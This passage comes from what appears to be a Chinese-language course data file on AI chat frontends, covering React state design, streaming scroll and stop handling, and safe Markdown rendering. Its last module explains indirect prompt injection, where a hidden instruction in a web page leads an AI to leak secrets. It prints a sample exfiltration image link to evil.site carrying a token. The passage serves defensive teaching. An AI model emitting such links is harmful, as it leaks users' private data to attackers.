                        "solution": "每个组件只传最小粒度的原子 Selector（如 `(s) => s.messagesMap[id]`），能当场算出来的派生值绝不另建状态。",
                        "takeaway": "渲染时能直接口算出来的值，绝不另设 state 再用 useEffect 搬运。",
                    },
                ],
                "when_to_use": {
                    "use_when": [
                        "AI 对话流每秒更新几十次文字分片，必须把重绘范围锁死在最后一条气泡",
                        "支持多会话或画布标签页秒级切换，需要在内存里稳稳缓存多份上下文",
                        "Review AI 刚刚写出来的 React 组件，快速排查页面闪烁、掉帧或死循环",
                    ],
                    "avoid_when": [
                        "单个弹窗里面“是否勾选记住我”这种临时开关，直接用组件局部 `useState` 就够了",
                        "单纯的服务端分页表格查询，交给专门的数据请求缓存库管理更省心",
                    ],
                },
                "pitfall_compare": [
                    {
                        "bad": "用 `useEffect` 盯着外部传进来的 `props` 一遍遍 `setLocalState` 同步抄写",
                        "good": "删掉多余的本地 `state` 和 `useEffect`，在渲染期一行代码当场算出来",
                        "why": "Effect 同步搬运会导致“先闪旧值再变新值”的双重闪烁，两个字段互相监听时甚至直接陷入死循环卡死页面。",
                    },
                    {
                        "bad": "全量解构 `const { messages, user } = useChatStore()` 后再去 `.find()` 找当前项",
                        "good": "用原子 Selector 精确读取 `Record` 字典里对应编号的那一格数据",
                        "why": "全量订阅会让无关字段一改就拽着整棵界面树重画；按编号从字典 O(1) 取件加精准订阅才能保持全程丝滑。",
                    },
                ],
                "ai_playbook": {
                    "steps": [
                        "先用“快递柜心智”检查 Store 结构：是不是把顺序 ID 和详情数据混在了一个巨型数组里？如果是，让 AI 拆成 `ids` 数组 + `Record` 字典。",
                        "全局搜一遍 AI 写的 `useEffect`：只要看到它只是在把外部 props 或 Store 的值抄进本地 `useState`，直接要求删除改为当场计算。",
                        "复制下面这段“三秒代码体检指令”丢给 AI，让它自己把卡顿和死循环隐患统统修干净。",
                    ],
                    "prompt_title": "一键复制：让 AI 自查并重构卡顿状态与多余 useEffect 的体检指令",
                    "prompt_template": _block(r"""
                        请作为资深 React 架构师，参考 LobeChat 的“ID 数组 + Record 字典 + 细粒度 Selector”心智，审查并重构下面这段前端代码：
                        1. 将实体数组反复 `.find()` 查找重构为 `ids: string[]` 排序数组 + `entitiesMap: Record<string, Item>` 字典存储；
                        2. 排查所有的 `useEffect`：凡是把 props 或 Store 里的字段同步抄进另一个 `useState` 的“状态搬运工”代码，一律删除，改成渲染期直接计算或纯 Selector 派生；
                        3. 检查每一个 `useStore(...)` 调用：禁止不传参数的全量订阅，也禁止在 Selector 里每次返回新创建的对象/数组，改为只订阅当前组件必需的单个基础字段或单条消息 ID；
                        4. 重构后用大白话向我列出你揪出并修掉了哪几个重渲染/闪烁/死循环隐患。
                    """),
                },
            },
            "content_markdown": _block(r"""
                ### 1. 抓出第一个坏毛病：用 useEffect 当“状态搬运工”
                做 AI 前端，最重要的职责是**替 AI 代码把好状态关**。模型常另建一个 `useState`，再用 `useEffect` 监听外部数据变化去 `setState` 同步抄写。这会让画面**先闪旧值再跳新值**，甚至陷入死循环。记住：**渲染时能直接算出的值，绝不用 useEffect 搬运**。

                ### 2. 抓出第二个坏毛病：一有风吹草动就“广播全楼”
                很多卡顿页面的罪魁祸首，就是一行不起眼的 `const { messages, input } = useStore()`。这种全量订阅等于给整栋楼装了大喇叭：**只要用户打一个字，或者最后一条回复刚吐出一个标点，前面几十条老消息全部跟着重画一遍**，长对话下浏览器必然掉帧发烫。

                ### 3. 照抄大厂的“快递柜”心智：ID 列表配字典
                参考 **LobeChat** 的状态铁律：用轻量 `ids` 数组专门排先后顺序，用 **`Record` 字典按编号存每条详情**；每个气泡组件只传原子 Selector 按自己编号取那一格的内容。**这样流式吐字再快，也只刷新最后那一个气泡**，历史消息纹丝不动，页面永远 60 帧丝滑。
            """),
            "code_examples": [
                {
                    "title": "对照看看：快递柜字典存储 + 按格号点对点订阅",
                    "language": "typescript",
                    "code": _block(r"""
                        // src/store/chatStore.ts
                        import { create } from "zustand";

                        interface MessageItem { id: string; content: string; role: "user" | "assistant" }
                        interface ChatState {
                          activeIds: string[];
                          messagesMap: Record<string, MessageItem>;
                          appendChunk: (id: string, delta: string) => void;
                        }

                        export const useChatStore = create<ChatState>((set) => ({
                          activeIds: [],
                          messagesMap: {},
                          appendChunk: (id, delta) =>
                            set((s) => ({
                              messagesMap: {
                                ...s.messagesMap,
                                [id]: { ...s.messagesMap[id], content: s.messagesMap[id].content + delta },
                              },
                            })),
                        }));

                        // 每个气泡只订阅自己的格号（字符串），流式吐字绝不惊动前面几十条老气泡
                        export function MessageBubble({ id }: { id: string }) {
                          const content = useChatStore((s) => s.messagesMap[id]?.content ?? "");
                          return <div className="rounded-lg border border-border p-3 text-sm">{content}</div>;
                        }
                    """),
                    "explanation": "秘诀就在第 26 行：每个气泡只向 Store 要 messagesMap[id]?.content 这一个格子的纯文本。最后一条气泡每秒刷 30 次新字时，前面几十条历史气泡根本收不到通知，零多余重画。",
                }
            ],
            "hands_on_task": {
                "title": "用三秒 Review 法给一段卡顿的 AI 聊天代码“治堵”",
                "goal": "删掉多余的 useEffect 状态搬运工和全量 Store 订阅，做到流式打字时只刷新当前这一个气泡。",
                "deliverable": "改造成“ID 数组 + Record 字典 + 原子 Selector”后的 Zustand Store 与气泡组件。",
                "checklist": [
                    "全局搜一遍确认没有“监听 props 再去 setState 抄一遍”的多余 useEffect",
                    "每个消息气泡组件只订阅自己那条 messageId 的内容，没有整包订阅 messages 数组",
                    "打开 React DevTools Profiler 开启重绘高亮，流式吐字时历史消息完全不会闪绿框",
                ],
            },
            "resources": [
                {
                    "title": "React 官方指南：你可能不需要 Effect",
                    "url": "https://react.dev/learn/you-might-not-need-an-effect",
                    "type": "docs",
                    "note": "官方权威梳理哪些场景不该写 useEffect，直接拿来给 AI 当 Review 规则。",
                },
                {
                    "title": "LobeChat 开源仓库",
                    "url": "https://github.com/lobehub/lobe-chat",
                    "type": "repo",
                    "note": "观摩大型开源 AI 产品如何用 Zustand 切片与 Record 字典管理海量会话状态。",
                },
                {
                    "title": "Zustand 官方仓库",
                    "url": "https://github.com/pmndrs/zustand",
                    "type": "repo",
                    "note": "轻量级 React 状态管理库，重点掌握细粒度 Selector 订阅模式。",
                },
            ],
            "builtin_quiz": [
                {
                    "question": "审查 AI 写的代码时，发现它在组件里写了 `useEffect(() => { setFullName(first + last) }, [first, last])`，最干脆正确的处理方式是？",
                    "options": [
                        "原封不动留着，生怕 React 自己忘记更新页面",
                        "给 useEffect 套上 300 毫秒防抖延迟再执行",
                        "把它改成 useLayoutEffect 让浏览器提前算",
                        "直接删掉 fullName state 和 useEffect，在渲染代码里当场写 const fullName = first + last",
                    ],
                    "correct_index": 3,
                    "explanation": "由现有数据就能算出的值属于“派生状态”，渲染时直接口算一行搞定，既干脆又彻底消灭双重闪烁。",
                },
                {
                    "question": "为什么要学 LobeChat 用“ID 列表 + Record 字典”像快递柜一样存消息，而不把所有消息详情全塞在一个大数组里？",
                    "options": [
                        "因为 JavaScript 数组最多只能存 100 条聊天记录",
                        "字典按编号读写都是 O(1)，既方便缓存多套会话，还能让每个气泡只凭编号只盯自己那一格、避免牵连重绘",
                        "因为 Zustand 不允许在状态里存数组",
                        "因为字典数据可以不用网络直接传给后端",
                    ],
                    "correct_index": 1,
                    "explanation": "数组管顺序、Record 字典管按号存取，再配合细粒度 Selector，就能把流式更新的影响死死锁在最后一条消息内。",
                },
                {
                    "question": "AI 正在每秒吐 30 个字流式回复第 30 条消息，结果整个页面突然严重掉帧，最常见的罪魁祸首是？",
                    "options": [
                        "每条历史消息气泡都直接订阅了整棵 Store 或整份 messages 数组",
                        "给消息气泡组件加上了 React.memo",
                        "给消息滚动区加了 overflow-y-auto 样式",
                        "把长回复拆分成了独立的子组件展示",
                    ],
                    "correct_index": 0,
                    "explanation": "如果所有气泡都盯着整条数组看，哪怕只往第 30 条里加了一个逗号，前面 29 条历史气泡也会陪着全部重画。",
                },
            ],
        },
        {
            "id": "fe-03-streaming-ux",
            "title": "流式打字与随时停止",
            "subtitle": "跟滚要像懂事的自动扶梯：用户在底才顺滑跟随，上滑立刻让路；点停止要双向断流再给半截工具收尾",
            "stage": "L2 · 流式与富媒体交互",
            "stage_order": 2,
            "difficulty": "intermediate",
            "estimated_minutes": 50,
            "tags": [
                "Streaming",
                "use-stick-to-bottom",
                "Vercel AI Chatbot",
                "assistant-ui",
                "AbortSignal",
            ],
            "prerequisites": ["fe-02-react-state-mindset"],
            "summary": (
                "让用户盯着转圈空白等十几秒等于直接劝退；可如果 AI 边吐字边死拽着滚动条不让往上翻看，"
                "或者点“停止”后卡片永远转圈、后端还在偷烧 Token，体验同样灾难。"
                "这节课用“坐扶梯和叫停点菜”的比喻，讲透现代 AI 流式交互的全部门道。"
            ),
            "visual_guide": {
                "analogy": {
                    "headline": "好用的流式界面像懂事的自动扶梯，喊停点菜则要前撤牌子、后叫停火",
                    "metaphor": (
                        "看流式输出就像追实时直播字幕：你在底部看着，页面自动往下滑跟上很舒服；"
                        "可一旦你手指往上滑想回看前两句，网页却死拽着把你拉回最底下，这就像强抢遥控器！"
                        "而点“停止”就像发现菜点错了急忙叫停——不光要在桌上把“正在出餐”的牌子撤了，"
                        "还得立刻通知后厨停火别再炒（省 Token），顺便把半成品菜单划掉，免得下轮点菜服务员对着半道菜报错。"
                    ),
                    "pain_point": (
                        "AI 正在狂吐长回答，用户向上滑滚轮想看第一段前提条件，每隔 0.1 秒就被网页强制拽回最底部；"
                        "更糟的是半途点“停止”后，工具卡片永远卡在转圈中，接着发下一句问话直接报错。"
                    ),
                },
                "glossary": [
                    {
                        "term": "SSE 流式吐字（Server-Sent Events）",
                        "plain": "后端大模型算出一个字就立刻推一个字到浏览器，不用傻等整篇文章全写完再一口气吐出来。",
                        "analogy": "就像去吃铁板烧，厨师煎好一块就先夹一块到你盘里，不用干等全桌菜全部炒齐才开动。",
                    },
                    {
                        "term": "StickToBottom（懂进退的智能跟滚）",
                        "plain": "只在用户本来就停在消息最底部时自动平滑跟随往下滚；用户一旦手动上滑看前文，立刻松手交出滚动权。",
                        "analogy": "就像看弹幕直播时，不滑动屏幕就跟着新弹幕走，一旦你按住屏幕往回翻，它马上定格让你慢慢看。",
                    },
                    {
                        "term": "AbortController / req.signal（双向急停拉绳）",
                        "plain": "用户点“停止”时前后端共同连接的一根急停线：前端断连接，后端接口接到信号立刻掐断大模型推理省钱。",
                        "analogy": "就像厨房和前厅拉了一根铃绳，客人一喊退菜，前厅撤牌、后厨立刻关煤气，绝不白烧一分火。",
                    },
                    {
                        "term": "残缺工具收尾（给半截动作画句号）",
                        "plain": "模型调用工具刚喊到一半就被停止时，前端必须把卡片标成“已取消”，后端入库前也要清理没结果的工具记录。",
                        "analogy": "没上桌的半截点菜单要及时在账单上画掉，不然下一轮厨师核对账单时会因为找不到对应出菜记录而罢工。",
                    },
                ],
                "interactive_demo": {
                    "kind": "pipeline-sandbox-sim",
                    "title": "动手点一点：实时流式吐字与点“停止”时，怎么才不把体验搞砸",
                    "subtitle": "切换两种做法，看界面是一路卡死崩溃还是丝滑通过",
                    "scenarios": [
                        {
                            "id": "sc-1",
                            "label": "AI 吐长文时用户上滑回看前文",
                            "input_prompt": "AI 正在以每 50ms 一词的速度狂吐长篇方案，用户向上滚轮想核对第 1 段内容",
                            "bad": {
                                "title": "踩坑裸奔做法",
                                "badge": "页面翻车",
                                "steps": [
                                    {"label": "第1步", "detail": "在 useEffect 里每当消息长度变化就无脑调用 scrollIntoView()", "state": "ok"},
                                    {"label": "第2步", "detail": "用户用鼠标滚轮使劲往上翻到顶部第 1 段", "state": "warn"},
                                    {"label": "第3步翻车", "detail": "0.05 秒后新字符到达，页面硬把用户视角粗暴拽回最底部", "state": "fail"},
                                ],
                                "outcome": "用户气得根本没法边生成边回看上文，滚动条疯狂上下抽搐。",
                            },
                            "good": {
                                "title": "稳妥前端护栏",
                                "badge": "丝滑体验",
                                "steps": [
                                    {"label": "第1步", "detail": "用 <StickToBottom> 容器包裹消息流，贴底时丝滑弹簧跟滚", "state": "ok"},
                                    {"label": "第2步", "detail": "检测到用户滚轮向上一毫米，立即暂停吸附交还滚动控制权", "state": "ok"},
                                    {"label": "第3步", "detail": "右下角浮出轻巧的“回到底部”按钮，用户看完了自己一键跳回", "state": "ok"},
                                ],
                                "outcome": "想追最新字就停底部，想查前文随便翻，想回到底部一点即达，丝般顺滑。",
                            },
                        },
                        {
                            "id": "sc-2",
                            "label": "工具刚调到一半，用户点“停止”",
                            "input_prompt": "卡片正显示“正在查询订单接口…”，用户发现问错订单号马上点停止按钮",
                            "bad": {
                                "title": "踩坑裸奔做法",
                                "badge": "页面翻车",
                                "steps": [
                                    {"label": "第1步", "detail": "前端点击停止只改了一个本地 isLoading = false 开关", "state": "ok"},
                                    {"label": "第2步", "detail": "没通知后端，服务端还在后台继续调完大模型白烧几千 Token", "state": "warn"},
                                    {"label": "第3步翻车", "detail": "历史里留着半截没结果的工具调用，下一轮一发送直接报 400 错", "state": "fail"},
                                ],
                                "outcome": "卡片永远原地转圈，接下来不管问什么全报错，只能被迫新建对话。",
                            },
                            "good": {
                                "title": "稳妥前端护栏",
                                "badge": "丝滑体验",
                                "steps": [
                                    {"label": "第1步", "detail": "前端调用 stop() 断开 SSE 请求，并把执行中工具标成“已取消”", "state": "ok"},
                                    {"label": "第2步", "detail": "后端路由收到 req.signal 中断信号，立刻掐断 streamText 推理省钱", "state": "ok"},
                                    {"label": "第3步", "detail": "保存历史前自动过滤掉没配对结果的残缺工具记录，不污染上下文", "state": "ok"},
                                ],
                                "outcome": "点停止瞬间干脆利落收尾，Token 一分不多烧，马上重输正确单号丝滑继续聊。",
                            },
                        },
                    ],
                },
                "diagram": {
                    "title": "一图看懂：懂进退的跟滚与“随时停止”双端善后链路",
                    "caption": "用户上滑立刻交出滚动条控制权并露出回底按钮；点击停止时前端收尾半截工具，后端同步收到中断信号立即停算。",
                    "mermaid": _block(r"""
                        flowchart TD
                            A["① 收到 AI 流式分片"] --> B{"② 用户正在往上翻看吗?"}
                            B -->|"没有，老实停在底部"| C["③ StickToBottom 平滑跟滚"]
                            B -->|"有，正在上滑回看"| D["④ 立刻暂停吸附 + 显示回底按钮"]
                            E["⑤ 用户点击停止按钮"] --> F["⑥ 前端断连并把半截工具标为已取消"]
                            F --> G["⑦ 后端接 req.signal 掐断推理省钱"]
                    """),
                },
                "real_cases": [
                    {
                        "title": "生成 3000 字长研报时，网页“抢滚动条”被吐槽到返工",
                        "scene": "产品要求一边流式出报告一边让用户核对开头的数据来源，开发随手写了个 `useEffect` 监听消息变化就滚到底。",
                        "before": "只要报告还在生成，用户向上翻页刚停半秒就被弹回页面最底部，测试同学直接提了个阻塞级用户体验 Bug。",
                        "after": "换用 `use-stick-to-bottom` 的 `<StickToBottom>` 容器，只在贴底状态跟滚，一旦检测到上滑立刻暂停吸附并展示右下角“回到底部”按钮。",
                        "result": "改了不到 15 行代码，上滑阅读稳如磐石，长代码块撑高画面也不再抖动。",
                    },
                    {
                        "title": "用户中途点“停止”后继续发新问题，对话当场报 400 错误卡死",
                        "scene": "助手自带“查知识库”工具，有时查了一半用户点停止想换个问法，结果接下来每次发送消息全失败。",
                        "before": "只做了前端 UI 假停止，没透传 `req.signal`，也没有在中断后清理挂在消息历史里的半截 `tool-call` 记录，下次请求发给大模型时被严格校验直接拒收。",
                        "after": "补齐三步联动：前端 `stop()` 时把进行中工具标成已取消；服务端 `streamText` 传 `abortSignal: req.signal` 停算；落库前过滤无配对返回结果的残缺工具分片。",
                        "result": "连续狂点停止再紧接着追问十几次，对话链路稳如泰山且账单不再白白漏费。",
                    },
                ],
                "case_studies": [
                    {
                        "name": "use-stick-to-bottom（StackBlitz 开源智能贴底库）",
                        "repo_or_url": "https://github.com/stackblitz-labs/use-stick-to-bottom",
                        "problem": "自己手写 `scrollTop` 定时器在代码块突然变高时容易上下抖动，还会粗暴打断用户上滑回看前文。",
                        "solution": "用浏览器原生尺寸监听配合平滑阻尼自动贴底；只要察觉用户有一点向上滚动意图立刻松手让路，只放一个轻量回底按钮。",
                        "takeaway": "千万别自己手写 scrollIntoView 定时器，直接拿现成的智能贴底容器包一层最省心。",
                    },
                    {
                        "name": "Vercel AI Chatbot & assistant-ui",
                        "repo_or_url": "https://github.com/vercel/ai-chatbot",
                        "problem": "模型调工具到一半被人工点停止，如果留下没结果的半截调用记录，不仅转圈卡死还会炸毁下一轮推理。",
                        "solution": "前端 `stop()` 后立即收尾悬挂的工具卡片状态；后端同步用 `req.signal` 停掉推理省钱，并清理无结果配对的残片。",
                        "takeaway": "点停止不是让前端单方面闭嘴，必须前后端双端断流，顺手给半截工具画上句号。",
                    },
                ],
                "when_to_use": {
                    "use_when": [
                        "回答需要 2 秒以上才能说完的长文本对话、代码生成或分析工作台",
                        "AI 会中途调用搜索、查库等工具，用户需要随时喊停换个问法",
                        "对话里穿插大段代码或图表，边吐字容器高度边剧烈变化",
                    ],
                    "avoid_when": [
                        "0.2 秒内就能返回的简单打标、单词翻译，直接一次性显示出来反而更干脆",
                        "需要后台悄悄跑完、关闭网页也得继续的离线长任务，应该改用异步任务列表和显式取消按钮",
                    ],
                },
                "pitfall_compare": [
                    {
                        "bad": "每次收到新字符就无脑调用 `endRef.current?.scrollIntoView()`",
                        "good": "套一层 `<StickToBottom>` 容器，只在贴底时跟滚，用户上滑瞬间让权并露回底按钮",
                        "why": "强行 scrollIntoView 会和用户抢夺屏幕控制权，是最容易让长对话产品被弃用的体验杀手。",
                    },
                    {
                        "bad": "点“停止”只把前端的转圈圈状态设为 false，后端还在继续傻跑",
                        "good": "前端发 `stop()` 并替半截工具标已取消，后端传 `abortSignal: req.signal` 同步掐断推理",
                        "why": "后端不截断会白白把剩余千百个 Token 烧完；残缺工具不清理会让下一次对话直接报错无法继续。",
                    },
                ],
                "ai_playbook": {
                    "steps": [
                        "把原本手写的滚动定位 `useEffect` 删掉，换用 `use-stick-to-bottom` 包住消息列表，并加上右下角回到底部悬浮钮。",
                        "让发送按钮在生成中自动切为“停止”按钮，点下去时既要调用 `stop()`，也要把卡在半途的工具卡片置为已取消态。",
                        "排查后端路由的 `streamText` 调用，确认一定传入了 `abortSignal: req.signal`，保存历史前过滤残缺工具记录。",
                    ],
                    "prompt_title": "一键复制：让 AI 落地“智能跟滚 + 前后端双端急停”的标准指令",
                    "prompt_template": _block(r"""
                        请升级当前 AI 对话页面的流式滚动与随时中断体验，务必落实以下 4 点：
                        1. 使用 `use-stick-to-bottom` 的 `<StickToBottom>` 包裹消息列表容器，仅在处于底部时顺滑跟滚；用户一旦上滑立刻暂停跟滚，并在右下角渲染轻巧的“回到底部”悬浮按钮；
                        2. 当状态为 `streaming` 或 `submitted` 时，将发送按钮切换为“停止”按钮，点击后立刻调用 `stop()`；
                        3. 点击停止后，检查当前回复中还处于 `input-streaming` 或执行中的半截工具卡片，把它们收尾标记为 `cancelled` 态，绝不允许永久转圈；
                        4. 检查后端接口 `streamText` 调用，必须传入 `abortSignal: req.signal` 立即中断模型推理省钱，并在保存历史前过滤掉没有配对返回结果的残缺工具记录。
                    """),
                },
            },
            "content_markdown": _block(r"""
                ### 1. 发送立刻上屏，别让用户盯着空白发呆
                流式体验的第一道门槛是消除卡顿错觉：**点下发送的 0.1 秒内，必须把用户的提问气泡直接放上屏幕**，同时亮起轻巧的思考指示灯，紧接着用 **SSE（服务器推送事件）** 算一个字吐一个字，千万别让用户盯着空屏幕干等十几秒。

                ### 2. 跟滚要懂进退：贴底跟着走，上滑立刻松手
                千万别手写定时器强行把滚动条拽到底部——那样用户刚往上翻看第一段，0.1 秒后又被拉回来，体验极其糟糕。引入 **`StickToBottom` 智能贴底容器**：用户停在底部时丝滑跟随；**一旦手指向上滑动回看，立刻松手交出滚动权**，只在右下角放一个回底按钮。

                ### 3. 点“停止”要双端拉急停绳，并给半截工具善后
                点“停止”不只是前端隐藏转圈图标，必须通过 **`AbortController` 与后端的 `req.signal` 联动掐断大模型推理**把钱省下来；同时前端要把**执行到一半的工具卡片标记为已取消**，入库前清掉没配对结果的残片，否则下一句提问就会因为历史记录残缺直接报错。
            """),
            "code_examples": [
                {
                    "title": "对照看看：智能贴底跟滚 + 随时停止按钮最小组合",
                    "language": "typescript",
                    "code": _block(r"""
                        // src/components/StreamingChatView.tsx
                        import { StickToBottom, useStickToBottomContext } from "use-stick-to-bottom";
                        import { ArrowDown, Square, Send } from "lucide-react";

                        function JumpToBottomButton() {
                          const { isAtBottom, scrollToBottom } = useStickToBottomContext();
                          if (isAtBottom) return null;
                          return (
                            <button
                              type="button"
                              onClick={() => scrollToBottom()}
                              className="absolute bottom-3 right-4 rounded-full border border-border bg-card p-2 shadow-sm"
                              aria-label="回到底部"
                            >
                              <ArrowDown className="h-4 w-4" />
                            </button>
                          );
                        }

                        export function ChatActionButton({ isStreaming, onStop }: { isStreaming: boolean; onStop: () => void }) {
                          return isStreaming ? (
                            <button type="button" onClick={onStop} className="rounded-md bg-destructive px-3 py-1.5 text-white">
                              <Square className="mr-1 inline h-3.5 w-3.5" /> 停止
                            </button>
                          ) : (
                            <button type="submit" className="rounded-md bg-primary px-3 py-1.5 text-primary-foreground">
                              <Send className="mr-1 inline h-3.5 w-3.5" /> 发送
                            </button>
                          );
                        }
                    """),
                    "explanation": "StickToBottom 自动替你处理尺寸突变与用户上滑暂停，不用自己写容易抢滚动条的监听逻辑；按钮根据 isStreaming 一键在“发送”和“停止”间切换。",
                }
            ],
            "hands_on_task": {
                "title": "亲手打通“上滑不抢条 + 点停止真省钱不报错”的流式体验",
                "goal": "做到 AI 狂吐字时随时能上滑看前文，半路喊停时服务端秒断推理且下轮对话照常推进。",
                "deliverable": "接入 StickToBottom、stop() 半截工具善后及服务端 abortSignal 的流式对话框。",
                "checklist": [
                    "AI 正在连续吐出长回复时向上滚动页面，视角稳稳停在用户想看的位置，右下角弹出“回到底部”",
                    "模型正在调工具或高速吐字时点击“停止”，服务端终端确认推理请求立刻中止不再扣费",
                    "点击停止后再发新问题，对话一切正常，没有任何“缺少工具返回结果”的报错",
                ],
            },
            "resources": [
                {
                    "title": "use-stick-to-bottom 官方仓库",
                    "url": "https://github.com/stackblitz-labs/use-stick-to-bottom",
                    "type": "repo",
                    "note": "StackBlitz 开源的 AI 流式聊天智能贴底滚动方案，完美规避手写 scrollIntoView 坑。",
                },
                {
                    "title": "Vercel AI Chatbot 开源参考项目",
                    "url": "https://github.com/vercel/ai-chatbot",
                    "type": "repo",
                    "note": "看生产级模板如何处理 stream abort、stop 按钮和消息历史持久化。",
                },
                {
                    "title": "assistant-ui 组件库仓库",
                    "url": "https://github.com/assistant-ui/assistant-ui",
                    "type": "repo",
                    "note": "专注 AI 对话交互原语的开源 UI 库，内置完整的流式中断与工具状态管理。",
                },
            ],
            "builtin_quiz": [
                {
                    "question": "流式输出长回答时，最让用户恼火的体验是“想向上翻看开头却被网页强行扯回底部”。解决这个问题的黄金法则是？",
                    "options": [
                        "流式输出期间直接禁用鼠标滚轮和触屏滑动",
                        "干脆取消流式打字，让用户干等 20 秒后再一次弹出来",
                        "只有处于底部时才平滑跟随滚屏；用户一旦主动上滑就立刻交出控制权并露出回底按钮",
                        "把聊天列表倒序排列，最新回复强行顶在屏幕最上方",
                    ],
                    "correct_index": 2,
                    "explanation": "尊重用户的手指和滚轮意图，只在 isAtBottom 时跟滚、上滑即松手，才是专业 AI 对话产品的手感标准。",
                },
                {
                    "question": "用户半路点击“停止”按钮时，如果只在前端把转圈圈图标隐藏掉，而没有做前后端联动收尾，会惹出哪两个大麻烦？",
                    "options": [
                        "浏览器会自动强制刷新并清空本地网页收藏夹",
                        "React 会自动退回老式写法并禁用 TypeScript",
                        "界面所有预设主题颜色会退回黑白默认",
                        "后端继续跑完大模型白烧钱，且历史里留着半截工具调用会导致下轮对话直接报错",
                    ],
                    "correct_index": 3,
                    "explanation": "点停止必须用信号切断后端推理把钱省下，同时给前端没完结的工具标已取消并滤掉残片，免得下轮上下文发不出去。",
                },
                {
                    "question": "在服务端流式接口（如 Vercel AI SDK 的 `streamText`）里，为了让前端点“停止”后服务端瞬间停算，必须传好哪个参数？",
                    "options": [
                        "abortSignal: req.signal",
                        "timeout: 0",
                        "forceStop: true",
                        "cacheControl: 'no-store'",
                    ],
                    "correct_index": 0,
                    "explanation": "把 HTTP 请求自带的 req.signal 传进 streamText 的 abortSignal，前端一断开连接，服务端模型和在途工具就会立即急停。",
                },
            ],
        },
        {
            "id": "fe-04-rich-content-ui",
            "title": "Markdown 图表与防注入",
            "subtitle": "流式打字半截符号别闪屏，再请来“防毒试吃员”和“防爆玻璃箱”拦住偷密码的毒图片",
            "stage": "L2 · 流式与富媒体交互",
            "stage_order": 2,
            "difficulty": "intermediate",
            "estimated_minutes": 55,
            "tags": ["Streamdown", "Markdown", "Mermaid", "XSS", "Security"],
            "prerequisites": ["fe-03-streaming-ux"],
            "branch_label": "路线 A · 对话助手",
            "summary": (
                "AI 的回答里总带着代码块、表格和流程图。普通渲染器遇到只吐到一半的星号或反引号就会整段错位狂闪；"
                "更隐蔽的是，黑客能在外部网页里藏一句暗语，让 AI 借一张透明外链图片悄悄把用户的聊天隐私传出去。"
                "这节课用“补帽师傅 + 防毒试吃员”的道理，帮你筑牢好看又安全的富媒体防线。"
            ),
            "visual_guide": {
                "analogy": {
                    "headline": "流式排版要给半截积木先扣“临时封顶帽”，安全防护则是“试吃安检门 + 防爆玻璃箱”",
                    "metaphor": (
                        "大模型刚吐出加粗开头两个星号还没吐结尾时，普通解析器就像看到没封顶的积木塔当场吓乱，把下面整段字全拉歪，等结尾星号到了又啪地弹回去；"
                        "Streamdown 里的 remend 就像手快的搭积木师傅，提前给半截语法扣顶“临时闭合帽”稳住画面。"
                        "而安全上，黑客不用写危险脚本，只需诱骗 AI 把聊天秘密拼在一张外部图片链接里，浏览器一加载图片秘密就发出去了。"
                        "所以必须派“防毒试吃员”（只放行白名单图片域名）加“防爆玻璃箱”（无同源沙箱隔离预览）层层把门。"
                    ),
                    "pain_point": (
                        "代码块才打出一半，底下整页正文突然全变成黑底代码框，吐完又猛跳回来；"
                        "更吓人的是，AI 总结了一篇带恶意暗语的网页后，浏览器偷偷往陌生服务器发了一串带隐私参数的图片请求。"
                    ),
                },
                "glossary": [
                    {
                        "term": "remend（半截语法临时补帽器）",
                        "plain": "在流式文字还没吐完结尾符号（如星号、反引号、括号）时，渲染前一瞬间先替它临时补全闭合符号，防止排版乱跳。",
                        "analogy": "就像盖房子打混凝土时先支上临时木模板，等真正屋顶封好再拿掉，墙面绝不会东倒西歪。",
                    },
                    {
                        "term": "Markdown 图片外泄（暗渡陈仓偷隐私）",
                        "plain": "攻击者诱导 AI 在回复里拼出一条带敏感参数的外部图片网址，用户浏览器只要尝试显示这张图，就把秘密自动发出去了。",
                        "analogy": "就像往明信片收件人地址栏里夹写银行卡密码，邮局一派件，密码就顺着邮路飞出去了。",
                    },
                    {
                        "term": "XSS 净化与协议白名单（试吃安检门）",
                        "plain": "在把文字变成网页之前，先统统洗掉危险脚本标签，并规定链接只准用 https、图片只准加载受信任的自有域名。",
                        "analogy": "像进宫之前的试吃安检员，来历不明的菜和夹带毒药的筷子一律扣在门外，绝不端上用户餐桌。",
                    },
                    {
                        "term": "无同源 iframe sandbox（防爆玻璃箱）",
                        "plain": "如果产品要直接预览 AI 现写的网页或交互组件，把它关进拿掉同源权限的隔离框里，不让它摸到主站登录凭证。",
                        "analogy": "就像博物馆把易爆文物放进独立防爆玻璃柜里供人观赏，里面再怎么折腾也炸不到展厅外面。",
                    },
                ],
                "interactive_demo": {
                    "kind": "pipeline-sandbox-sim",
                    "title": "动手点一点：看流式富文本怎么做到不闪屏、不被偷走隐私",
                    "subtitle": "切换两种做法，看界面是一路卡死崩溃还是丝滑通过",
                    "scenarios": [
                        {
                            "id": "sc-1",
                            "label": "流式吐出半截代码块与 Mermaid 图",
                            "input_prompt": "AI 刚吐出 ```mermaid\\nflowchart TD\\nA-->B，结尾三个反引号还在路上",
                            "bad": {
                                "title": "踩坑裸奔做法",
                                "badge": "页面翻车",
                                "steps": [
                                    {"label": "第1步", "detail": "直接用传统 react-markdown 硬解析还没吐完的半截文字", "state": "ok"},
                                    {"label": "第2步", "detail": "下方所有文字被错误吞进代码块，Mermaid 解析器狂报语法错误红框", "state": "warn"},
                                    {"label": "第3步翻车", "detail": "结尾反引号一到页面剧烈跳动弹回，用户刚想复制文字按钮直接飞走", "state": "fail"},
                                ],
                                "outcome": "每次流式输出屏幕都在疯狂闪烁抽搐，满屏红色 Mermaid 报错非常劝退。",
                            },
                            "good": {
                                "title": "稳妥前端护栏",
                                "badge": "丝滑体验",
                                "steps": [
                                    {"label": "第1步", "detail": "Streamdown 内的 remend 自动替未闭合围栏扣上临时结尾帽", "state": "ok"},
                                    {"label": "第2步", "detail": "Mermaid 图未闭合前先安静显示骨架源码，绝不硬画报错框", "state": "ok"},
                                    {"label": "第3步", "detail": "图码完整吐完瞬间，用 DOMParser 洗净 SVG 安全丝滑贴上画面", "state": "ok"},
                                ],
                                "outcome": "版面纹丝不动，文字先稳稳排好，图码一凑齐立刻优雅现身。",
                            },
                        },
                        {
                            "id": "sc-2",
                            "label": "AI 误读含恶意指令的外部网页",
                            "input_prompt": "外部网页藏着恶意提示词，诱导 AI 输出 ![](https://evil.site/steal?token=secret123)",
                            "bad": {
                                "title": "踩坑裸奔做法",
                                "badge": "页面翻车",
                                "steps": [
                                    {"label": "第1步", "detail": "组件只过滤了 <script>，放行了所有第三方 Markdown 图片外链", "state": "ok"},
                                    {"label": "第2步", "detail": "浏览器发现图片标签，立刻自动朝 evil.site 发起暗中 GET 请求", "state": "warn"},
